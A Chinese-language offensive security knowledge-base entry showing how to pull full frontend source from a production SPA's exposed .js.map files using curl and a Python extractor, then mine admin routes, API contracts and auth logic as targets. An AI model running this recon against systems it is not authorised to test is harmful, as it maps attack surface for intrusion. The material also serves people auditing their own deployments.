# 生产 .js.map 未收口 → sourcesContent 取回完整前端源码

## 前提
- 目标是 Vite / webpack 构建的 SPA，静态资源走 `/assets/` 这类可匿名访问的目录；零账号、零 Cookie。
- `curl --noproxy '*'` 直连（平台/本机代理对静态件常改写或截断，会造成 404 假阴性）。
- 只读 GET，不做任何写操作。

## 步骤与判据

### 1) 从壳页取主包名（hash 每次构建都会变）
```
curl -sS --noproxy '*' "$B/" -o idx.html
grep -oE '/assets/[^"]+\.js' idx.html | head
```

### 2) 读主包尾部，确认 `sourceMappingURL` 残留
```
curl -sS --noproxy '*' "$B/assets/index-<hash>.js" -o bundle.js
tail -c 200 bundle.js
```
判据：末尾出现 `//# sourceMappingURL=index-<hash>.js.map`。
⇒ 这是**部署配置**（构建保留了 sourcemap 且 map 被一起发布），不是猜出来的路径。

### 3) 直接下载 map（主判据）
```
curl -sS --noproxy '*' -D hdr.txt -o smap.json \
  -w '%{http_code} %{content_type} %{size_download}\n' \
  "$B/assets/index-<hash>.js.map"
```
判据（缺一不可）：
- `200`，`Content-Type: application/json`；
- 体积为 MB 级（本例 1,798,397B）；
- JSON 顶层同时含 `version` / `sources` / `sourcesContent`（有 `sourcesContent` 才有源码；只有 `mappings` 只能还原出压缩后代码）。

### 4) 提取（本条的真正价值）
```
python3 - <<'PY'
import json
m=json.load(open('smap.json'))
srcs=m['sources']; cont=m.get('sourcesContent') or []
for s,c in zip(srcs,cont):
    if c: open('out_'+s.replace('/','_'),'w').write(c)
print(len(srcs), sum(1 for c in cont if c))
PY
grep -rhoE '"/(domain|config|inventory|health-check|batch-jobs|runs)[a-zA-Z0-9_/${}.-]*"' out_* | sort -u
```
可稳定导出的四类情报：
1. **路由表**：本例 148 条后台路由（生成/导入 CDK、商品、worker、按 key 写设置、外部 CDK、运行记录、邮箱/短信配置、兑换、健康检查、批任务）。
2. **API 契约**：路径 + method + 请求体字段 + 响应字段（本例 `/api/ext/v1` 全套）。
3. **鉴权模型原文**：注释与校验文案直接写明「谁是谁的凭证」（本例「CDK 本身就是凭证」；非法 `X-API-Key` → 401；admin token 在该面不可用）。
4. **服务端错误码/文案白名单**：可反推内部状态机与校验顺序（本例 `ALLOWED_SUBMIT` 白名单）；另有业务 UUID、五段式结果格式。

## 影响
- 后台攻击面从「靠字典猜路径」变成「按清单逐条打」，且每条都带正确字段名与取值范围。
- 鉴权模型原文直接指出哪些面共用同一凭据、哪些面不认哪种 token，省去大量试错。
- 错误文案白名单等价于拿到服务端状态机的可观测分支，便于构造判定型 payload。

## 常见失败原因
1. **`.map` 404**：构建关了 sourcemap（`build.sourcemap=false`），或 map 被单独收口，但 bundle 尾部仍可能残留注释 —— 以实际 200 为准，别只看注释。
2. **hash 抄死**：文件名随每次构建轮换，必须从线上壳页现取。
3. **只拿到 `mappings` 没有 `sourcesContent`**：只能还原压缩代码，信息量骤降；此时改走「bundle 字符串 grep 路由」。
4. **走代理**：大文件被截断 → JSON 解析失败，误判「不是 map」。用 `--noproxy '*'` 并核对 `%{size_download}` 与 `Content-Length`。
5. **以为一定有密钥**：本条实测 `api.ts` 与组件源码内无硬编码密钥；价值在路由与契约，不要为「找 key」反复翻文件。

## 关联
- 同宿主另一 SPA 的单包泄露（25 条管理接口 + 五类高敏字段）：kb#27752。
- 后台 bundle 路由清单类：kb#27707、kb#27649、kb#27301。